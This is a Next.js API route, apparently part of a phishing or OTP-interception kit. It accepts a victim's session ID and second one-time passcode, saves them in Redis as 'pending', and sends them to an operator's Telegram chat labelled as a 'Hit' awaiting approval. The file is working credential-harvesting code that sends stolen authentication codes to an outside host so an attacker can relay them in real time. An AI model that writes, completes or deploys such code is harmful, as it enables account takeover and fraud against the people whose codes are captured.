import { NextResponse } from 'next/server';
import { redis } from '@/app/lib/redis';

export async function POST(request: Request) {
  try {
    const { sessionId, otp2 } = await request.json();
    const sessionKey = `session:${sessionId}`;
    
    const rawData = await redis.get(sessionKey);
    if (!rawData) return NextResponse.json({ success: false, message: 'Invalid session' });

    const session = typeof rawData === 'string' ? JSON.parse(rawData) : rawData;
    session.otp2 = otp2;
    session.status = 'pending';

    await redis.set(sessionKey, JSON.stringify(session), { ex: 3600 });

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `📱 *Hit [OTP 2 - Final]*\n🆔 ID: \`${sessionId}\`\n🔢 Code 2: \`${otp2}\`\n\n⏳ _Awaiting approval._`,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    return NextResponse.json({ success: false }, { status: 500 });
  }
}
